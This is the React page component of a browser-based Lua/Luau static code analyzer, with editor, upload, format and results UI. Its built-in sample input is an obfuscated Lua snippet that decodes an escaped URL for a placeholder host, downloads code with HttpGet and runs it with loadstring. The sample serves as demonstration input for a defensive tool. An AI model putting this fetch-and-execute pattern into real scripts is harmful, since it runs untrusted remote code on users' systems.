"use client";

import { useCallback, useMemo, useRef, useState } from "react";
import { Header } from "@/components/Header";
import { CodeEditor } from "@/components/CodeEditor";
import { Toolbar } from "@/components/Toolbar";
import { ResultsPanel } from "@/components/ResultsPanel";
import { useToast } from "@/components/ToastProvider";
import { runAnalysis } from "@/lib/analyzer";
import { formatCode } from "@/lib/analyzer/simplifier";
import { AnalysisResult } from "@/types/analyzer";
import { downloadTextFile } from "@/utils/format";
import { validateUploadedFile, MAX_SOURCE_CHARS } from "@/utils/sanitize";

const SAMPLE_CODE = `-- Paste Lua/Luau you own or are authorized to review, then click Analyze.
local _0x9f2 = "\\104\\116\\116\\112\\115\\58\\47\\47\\101\\120\\97\\109\\112\\108\\101\\46\\99\\111\\109"
local _0x1a4 = game:HttpGet(_0x9f2)
loadstring(_0x1a4)()
`;

export default function AnalyzerPage() {
  const [source, setSource] = useState(SAMPLE_CODE);
  const [result, setResult] = useState<AnalysisResult | null>(null);
  const [isAnalyzing, setIsAnalyzing] = useState(false);
  const fileInputRef = useRef<HTMLInputElement>(null);
  const { showToast } = useToast();

  const { lineCount, charCount } = useMemo(() => {
    return {
      lineCount: source.length ? source.split("\n").length : 0,
      charCount: source.length
    };
  }, [source]);

  const handleAnalyze = useCallback(() => {
    if (source.trim().length === 0) {
      showToast("error", "Paste some Lua/Luau code first.");
      return;
    }
    setIsAnalyzing(true);
    // Deferred to a microtask so the "Analyzing…" state paints first on
    // very large inputs; the analysis itself still runs entirely
    // synchronously in the browser.
    setTimeout(() => {
      try {
        const analysis = runAnalysis(source);
        setResult(analysis);
        if (analysis.truncated) {
          showToast("info", `Source exceeded ${MAX_SOURCE_CHARS.toLocaleString()} characters and was truncated for analysis.`);
        } else {
          showToast("success", "Analysis complete.");
        }
      } catch {
        showToast("error", "Something went wrong while analyzing this source.");
      } finally {
        setIsAnalyzing(false);
      }
    }, 30);
  }, [source, showToast]);

  const handleFormat = useCallback(() => {
    try {
      setSource((prev) => formatCode(prev));
      showToast("success", "Formatted.");
    } catch {
      showToast("error", "Could not format this source.");
    }
  }, [showToast]);

  const handleClear = useCallback(() => {
    setSource("");
    setResult(null);
  }, []);

  const handleCopy = useCallback(async () => {
    try {
      await navigator.clipboard.writeText(source);
      showToast("success", "Copied to clipboard.");
    } catch {
      showToast("error", "Copy failed. Your browser may be blocking clipboard access.");
    }
  }, [source, showToast]);

  const handleDownload = useCallback(() => {
    try {
      downloadTextFile("source.lua", source);
      showToast("success", "Download started.");
    } catch {
      showToast("error", "Download failed.");
    }
  }, [source, showToast]);

  const handleFileChange = useCallback(
    (e: React.ChangeEvent<HTMLInputElement>) => {
      const file = e.target.files?.[0];
      e.target.value = "";
      if (!file) return;

      const validation = validateUploadedFile(file);
      if (!validation.ok) {
        showToast("error", validation.reason || "This file can't be used.");
        return;
      }

      const reader = new FileReader();
      reader.onload = () => {
        setSource(String(reader.result ?? ""));
        showToast("success", `Loaded ${file.name}.`);
      };
      reader.onerror = () => showToast("error", "Could not read that file.");
      reader.readAsText(file);
    },
    [showToast]
  );

  return (
    <main className="flex min-h-screen flex-col bg-base-950">
      <Header />

      <div className="mx-auto flex w-full max-w-7xl flex-1 flex-col gap-4 px-4 py-5 sm:px-6">
        <div className="flex flex-wrap items-center justify-between gap-3">
          <div>
            <h1 className="font-mono text-lg font-semibold text-ink-100">Analyzer</h1>
            <p className="text-sm text-ink-500">
              Static analysis only — your code is never executed and never leaves this browser tab.
            </p>
          </div>
          <div className="flex items-center gap-2">
            <input ref={fileInputRef} type="file" accept=".lua,.luau,.txt" className="hidden" onChange={handleFileChange} />
            <button
              type="button"
              onClick={() => fileInputRef.current?.click()}
              className="rounded-md border border-base-border px-3.5 py-2 font-mono text-xs text-ink-300 transition hover:border-signal-cyan/40 hover:text-ink-100"
            >
              Upload file
            </button>
          </div>
        </div>

        <div className="grid flex-1 grid-cols-1 gap-4 lg:grid-cols-2">
          <div className="flex min-h-[420px] flex-col overflow-hidden rounded-md border border-base-border">
            <Toolbar
              lineCount={lineCount}
              charCount={charCount}
              isAnalyzing={isAnalyzing}
              onAnalyze={handleAnalyze}
              onFormat={handleFormat}
              onClear={handleClear}
              onCopy={handleCopy}
              onDownload={handleDownload}
            />
            <div className="flex-1">
              <CodeEditor value={source} onChange={setSource} />
            </div>
          </div>

          {/* Mobile-only primary CTA: keeps the required flow of
              Header -> Editor -> Analyze -> Results on small screens,
              without duplicating the full toolbar. Hidden on lg+ where
              the toolbar's Analyze button above the editor is already
              in view alongside the results panel. */}
          <button
            type="button"
            onClick={handleAnalyze}
            className="rounded-md bg-signal-cyan px-4 py-3 font-mono text-sm font-semibold text-base-950 shadow-glow transition hover:brightness-110 lg:hidden"
          >
            {isAnalyzing ? "Analyzing…" : "Analyze"}
          </button>

          <div className="min-h-[420px] lg:h-auto">
            {result ? (
              <ResultsPanel result={result} />
            ) : (
              <div className="flex h-full min-h-[420px] flex-col items-center justify-center rounded-md border border-dashed border-base-border bg-base-900/20 p-8 text-center">
                <p className="font-mono text-sm text-ink-500">
                  Results will appear here after you click <span className="text-signal-cyan">Analyze</span>.
                </p>
              </div>
            )}
          </div>
        </div>
      </div>
    </main>
  );
}
